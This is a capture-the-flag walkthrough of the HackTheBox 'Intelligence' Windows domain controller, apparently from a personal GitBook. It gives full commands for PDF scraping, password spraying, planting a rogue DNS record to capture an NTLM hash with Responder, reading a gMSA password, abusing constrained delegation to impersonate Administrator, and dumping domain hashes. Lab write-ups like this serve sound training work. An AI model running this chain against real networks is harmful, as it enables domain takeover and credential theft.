---
title: "Intelligence HackTheBox Writeup: Active Directory Delegation"
description: >-
  A HackTheBox Intelligence walkthrough covering PDF enumeration, DNS abuse,
  gMSA password recovery, and Kerberos delegation.
icon: microsoft
---

# Intelligence HackTheBox Writeup: Active Directory Delegation

{% embed url="https://app.hackthebox.com/machines/Intelligence" %}

{% hint style="warning" %}
**Skills covered**

* Web document enumeration and PDF metadata analysis
* Active Directory DNS abuse and NetNTLMv2 capture
* gMSA password recovery and constrained delegation
{% endhint %}

## Reconnaissance

Intelligence is a Windows Active Directory target. The path to domain compromise starts with predictable web documents and ends with Kerberos delegation abuse.

{% hint style="warning" %}
Run these steps only against your assigned Hack The Box target. Replace the target IP if your instance changes.
{% endhint %}

### Prepare the workspace

```bash
mkdir {nmap,content,scripts,exploit}

ping -c 1 10.129.95.154
```

<figure><img src="../../.gitbook/assets/image (1884).png" alt=""><figcaption></figcaption></figure>

### Scan all TCP ports

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.129.95.154 -oG allPorts
```

<figure><img src="../../.gitbook/assets/image (1885).png" alt=""><figcaption></figcaption></figure>

### Identify services and versions

The open ports identify the host as a domain controller. DNS, Kerberos, LDAP, SMB, and Global Catalog services are available.

```bash
nmap -sCV -p53,80,88,135,139,389,445,464,593,636,3268,3269,9389,49667,49691,49692,49711,49725,49744 10.129.95.154 -oN targeted
```

<figure><img src="../../.gitbook/assets/image.png" alt=""><figcaption></figcaption></figure>

### Add the target hostname

```bash
echo '10.129.95.154 intelligence.htb' >> /etc/hosts
```

### Inspect the web application

Port 80 hosts a website with downloadable PDF documents.

<figure><img src="../../.gitbook/assets/image (1886).png" alt=""><figcaption></figcaption></figure>

Two files reveal the naming convention:

documents/2020-01-01-upload.pdf

documents/2020-12-15-upload.pdf

The complete pattern is `/documents/YYYY-MM-DD-upload.pdf`.

<figure><img src="../../.gitbook/assets/image (1887).png" alt=""><figcaption></figcaption></figure>

### Enumerate PDF documents

The predictable filenames make bulk enumeration possible.

Create lists for candidate years, months, and days:

```bash
seq -w 2000 2026 > years.txt
seq -w 01 12 > months.txt
seq -w 01 31 > days.txt
```

<figure><img src="../../.gitbook/assets/image (1888).png" alt=""><figcaption></figcaption></figure>

Use an asynchronous script to retrieve the existing files:

```python
import asyncio
import aiohttp
import os
from datetime import datetime, timedelta

BASE_URL = "http://intelligence.htb/documents/{date}-upload.pdf"
OUTPUT_DIR = "downloaded_pdfs"
CONCURRENCY = 20

os.makedirs(OUTPUT_DIR, exist_ok=True)

async def download(session, date, semaphore):
    url = BASE_URL.format(date=date)

    async with semaphore:
        try:
            async with session.get(url, timeout=10) as response:
                if response.status == 200:
                    path = os.path.join(
                        OUTPUT_DIR, f"{date}-upload.pdf"
                    )
                    with open(path, "wb") as file:
                        file.write(await response.read())

                    print(f"[FOUND] {date}")
        except (aiohttp.ClientError, asyncio.TimeoutError) as error:
            print(f"[ERROR] {date}: {error}")

async def main():
    start = datetime(2000, 1, 1)
    end = datetime(2026, 12, 31)
    semaphore = asyncio.Semaphore(CONCURRENCY)

    async with aiohttp.ClientSession() as session:
        tasks = []
        while start <= end:
            date = start.strftime("%Y-%m-%d")
            tasks.append(download(session, date, semaphore))
            start += timedelta(days=1)

        await asyncio.gather(*tasks)

if __name__ == "__main__":
    asyncio.run(main())
```

The script retrieves 100 PDF files.

<figure><img src="../../.gitbook/assets/image (1889).png" alt=""><figcaption></figcaption></figure>

Review the downloaded documents. The file `2020-06-04-upload.pdf` contains useful credentials.

Its contents include a default password:

```bash
Welcome to Intelligence Corp!
Please login using your username and the default password of:
NewIntelligenceCorpUser9876
After logging in please change your password as soon as possible
```

<figure><img src="../../.gitbook/assets/image (1890).png" alt=""><figcaption></figcaption></figure>

The discovered password is:

* NewIntelligenceCorpUser9876

### Enumerate valid usernames

Start with Kerbrute to validate usernames against the domain controller:

```bash
kerbrute userenum --dc 10.129.95.154 -d intelligence.htb /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt -t 100
```

This wordlist does not return a useful result. The PDFs provide a better source of usernames.

Use ExifTool to inspect PDF metadata. The `Creator` field identifies document authors:

{% code overflow="wrap" %}
```bash
exiftool 2020-03-21-upload.pdf
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1891).png" alt=""><figcaption></figcaption></figure>

Extract every unique creator into a username list:

{% code overflow="wrap" %}
```bash
exiftool * | grep "^Creator" | awk -F': ' '{print $2}' | sort -u > users.txt
```
{% endcode %}

This produces the following candidate usernames:

> Anita.Roberts\
> Brian.Baker\
> Brian.Morris\
> Daniel.Shelton\
> Danny.Matthews\
> Darryl.Harris\
> David.Mcbride\
> David.Reed\
> David.Wilson\
> Ian.Duncan\
> Jason.Patterson\
> Jason.Wright\
> Jennifer.Thomas\
> Jessica.Moody\
> John.Coleman\
> Jose.Williams\
> Kaitlyn.Zimmerman\
> Kelly.Long\
> Nicole.Brock\
> Richard.Williams\
> Samuel.Richardson\
> Scott.Scott\
> Stephanie.Young\
> Teresa.Williamson\
> Thomas.Hall\
> Thomas.Valenzuela\
> Tiffany.Molina\
> Travis.Evans\
> Veronica.Patel\
> William.Lee

Validate the metadata-derived usernames with Kerbrute:

{% code overflow="wrap" %}
```bash
kerbrute userenum -d intelligence.htb --dc 10.129.95.154 users.txt
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1892).png" alt=""><figcaption></figcaption></figure>

### Identify a valid credential pair

Test the recovered default password against the validated usernames:

{% code overflow="wrap" %}
```bash
nxc smb 10.129.95.154 -u users.txt -p 'NewIntelligenceCorpUser9876' --continue-on-success
```
{% endcode %}

The password is valid for `Tiffany.Molina`:

* Tiffany.Molina
* NewIntelligenceCorpUser9876

<figure><img src="../../.gitbook/assets/image (1897).png" alt=""><figcaption></figcaption></figure>

### Enumerate the domain over RPC

Use the valid account to collect domain users and groups:

{% code overflow="wrap" %}
```bash
rpcclient -U 'Tiffany.Molina%NewIntelligenceCorpUser9876' 10.129.95.154 -c 'enumdomusers' | grep -oP '\[.*?\]' | grep -v 0x |tr -d '[]' > users.txt
```
{% endcode %}

{% code overflow="wrap" %}
```bash
rpcclient -U 'Tiffany.Molina%NewIntelligenceCorpUser9876' 10.129.95.154 -c 'enumdomgroups' | grep -oP '\[.*?\]' | grep -v 0x |tr -d '[]' > groups.txt
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1898).png" alt=""><figcaption></figcaption></figure>

Retrieve the domain controller hostname:

{% code overflow="wrap" %}
```bash
srvinfo
```
{% endcode %}

dc.intelligence.htb

<figure><img src="../../.gitbook/assets/image (1899).png" alt=""><figcaption></figcaption></figure>

### Enumerate SMB shares

Review the shares available to `Tiffany.Molina`:

{% code overflow="wrap" %}
```bash
smbmap -H "intelligence.htb" -u 'Tiffany.Molina' -p 'NewIntelligenceCorpUser9876'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1900).png" alt=""><figcaption></figcaption></figure>

The `users` share provides access to Tiffany's directory and the user flag:

{% code overflow="wrap" %}
```bash
smbclient --user 'Tiffany.Molina' --password 'NewIntelligenceCorpUser9876' "//10.129.95.154/users"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1901).png" alt=""><figcaption></figcaption></figure>

The `IT` share contains a PowerShell monitoring script:

{% code overflow="wrap" %}
```bash
smbclient --user 'Tiffany.Molina' --password 'NewIntelligenceCorpUser9876' "//10.129.95.154/IT" 
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1902).png" alt=""><figcaption></figcaption></figure>

The script runs every five minutes and checks DNS records beginning with `web`:

{% code overflow="wrap" %}
```powershell
��# Check web server status. Scheduled to run every 5min
Import-Module ActiveDirectory 
foreach($record in Get-ChildItem "AD:DC=intelligence.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=intelligence,DC=htb" | Where-Object Name -like "web*")  {
try {
$request = Invoke-WebRequest -Uri "http://$($record.Name)" -UseDefaultCredentials
if(.StatusCode -ne 200) {
Send-MailMessage -From 'Ted Graves <Ted.Graves@intelligence.htb>' -To 'Ted Graves <Ted.Graves@intelligence.htb>' -Subject "Host: $($record.Name) is down"
}
} catch {}
}
```
{% endcode %}

### Capture Ted Graves' NetNTLMv2 hash

The monitoring script uses default credentials when requesting each `web*` DNS record. Add a malicious record pointing at the attack host. The scheduled request captures Ted Graves' NetNTLMv2 authentication.

Use `dnstool.py` from Krbrelayx to add an `A` record for the attack host:

{% code overflow="wrap" %}
```bash
dnstool.py -u 'intelligence.htb\Tiffany.Molina' -p 'NewIntelligenceCorpUser9876' -a add -r web-attacker -d 10.10.15.2 10.129.95.154
```
{% endcode %}

This creates `web-attacker.intelligence.htb` and points it to the attack host.

<figure><img src="../../.gitbook/assets/image (1903).png" alt=""><figcaption></figcaption></figure>

Start Responder on the VPN interface:

{% code overflow="wrap" %}
```bash
sudo responder -I tun0 -v
```
{% endcode %}

The scheduled script sends an alert when the request fails:

```
if($request.StatusCode -ne 200) { 
    Send-MailMessage ... -Subject "Host: $($record.Name) is down" 
}
```

Use code with caution.

`-ne` means “not equal.” The condition triggers when the HTTP response is not `200 OK`, including when the attack host is unreachable.

After the scheduled check runs, Responder receives Ted Graves' NetNTLMv2 hash.

<figure><img src="../../.gitbook/assets/image (1904).png" alt=""><figcaption></figcaption></figure>

Crack the captured hash:

{% code overflow="wrap" %}
```bash
john --wordlist=`fzf-wordlists` hash
```
{% endcode %}

The recovered credentials are:

* Ted.Graves
* Mr.Teddy

<figure><img src="../../.gitbook/assets/image (1909).png" alt=""><figcaption></figcaption></figure>

Confirm that the password is valid:

{% code overflow="wrap" %}
```bash
nxc smb 10.129.95.154 -u 'Ted.Graves' -p 'Mr.Teddy'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1910).png" alt=""><figcaption></figcaption></figure>

### Identify gMSA password access

Collect Active Directory data with BloodHound:

{% code overflow="wrap" %}
```bash
bloodhound-python -u 'Ted.Graves' -p 'Mr.Teddy' -d intelligence.htb -dc dc.intelligence.htb -ns 10.129.95.154 -c All --zip
```
{% endcode %}

BloodHound shows that `Ted.Graves` belongs to `ITSUPPORT`. This group can read the gMSA password for `SVC_INT$`.

<figure><img src="../../.gitbook/assets/image (1911).png" alt=""><figcaption></figcaption></figure>

Retrieve the gMSA managed password:

{% code overflow="wrap" %}
```bash
bloodyAD --host "10.129.95.154" -d "intelligence.htb" -u "Ted.Graves" -p "Mr.Teddy" get object SVC_INT$ --attr msDS-ManagedPassword
```
{% endcode %}

The result includes the gMSA account's NT hash:

{% code overflow="wrap" %}
```bash
distinguishedName: CN=svc_int,CN=Managed Service Accounts,DC=intelligence,DC=htb
msDS-ManagedPassword.NT: 67a538aeaef84d68dbd6ef663f5b1d52
msDS-ManagedPassword.B64ENCODED: k8H5SXytk5MeEAa+PypNiWtv1TN6JjkPWh1euRFwZn6FokLRRvw07cXOIWno1sxAVZ0hw0lAiNH8hUUXRCp4TNRBz3Xnxja/syPKlW/720InEONz0zz0ONTmC9iw14Gue8OXm6ucPImIhVhqcOYrh6SZorVwG8nr2ihMsFCRPbl4wuwOOmv33zWa/hRuSg0k0stFMGcai6RzSOP9mhK91ZXvzdkxmB6i8SZLWnfXCNiexTgbRqY/u+d/cqAjkdBEmk7bZQQ+HWWsq3WXDQSQj39KGJ1cc+D8FpP/16zPmTin2LGP9j4YG7s5ntlhWrjphRtQl3XtUvxIjYb1qGbIug==
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1912).png" alt=""><figcaption></figcaption></figure>

### Abuse constrained delegation

The gMSA account can delegate to the domain controller.

<figure><img src="../../.gitbook/assets/image (1913).png" alt=""><figcaption></figcaption></figure>

First, identify the delegated service principal name (SPN):

{% code overflow="wrap" %}
```bash
pywerview get-netcomputer -u 'Ted.Graves' -p 'Mr.Teddy' -t 10.129.95.154 --full-data | grep msds-allowedtodelegateto
```
{% endcode %}

The delegation configuration exposes the required SPN:

* WWW/dc.intelligence.htb

<figure><img src="../../.gitbook/assets/image (1914).png" alt=""><figcaption></figcaption></figure>

Synchronize time with the domain controller before requesting a service ticket:

{% code overflow="wrap" %}
```bash
sudo ntpdate -u -b 10.129.95.154
```
{% endcode %}

{% code overflow="wrap" %}
```bash
getST.py -spn WWW/dc.intelligence.htb -impersonate Administrator intelligence.htb/svc_int -hashes :67a538aeaef84d68dbd6ef663f5b1d52
```
{% endcode %}

The ticket is saved as `Administrator@WWW_dc.intelligence.htb@INTELLIGENCE.HTB.ccache`.

<figure><img src="../../.gitbook/assets/image (1915).png" alt=""><figcaption></figcaption></figure>

Export the ticket cache:

{% code overflow="wrap" %}
```bash
export KRB5CCNAME="/workspace/exploit/blood/Administrator@WWW_dc.intelligence.htb@INTELLIGENCE.HTB.ccache"
```
{% endcode %}

Dump the domain hashes using Kerberos authentication:

<pre class="language-bash" data-overflow="wrap"><code class="lang-bash"><strong>secretsdump -k -no-pass intelligence.htb/Administrator@dc.intelligence.htb
</strong></code></pre>

<figure><img src="../../.gitbook/assets/image (1916).png" alt=""><figcaption></figcaption></figure>

Use the recovered Administrator hash to connect:

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.95.154 -u 'Administrator' -H '9075113fe16cf74f7c0f9b27e882dad3'
```
{% endcode %}

Retrieve the `root.txt` flag to complete the machine.

<figure><img src="../../.gitbook/assets/image (1917).png" alt=""><figcaption></figcaption></figure>
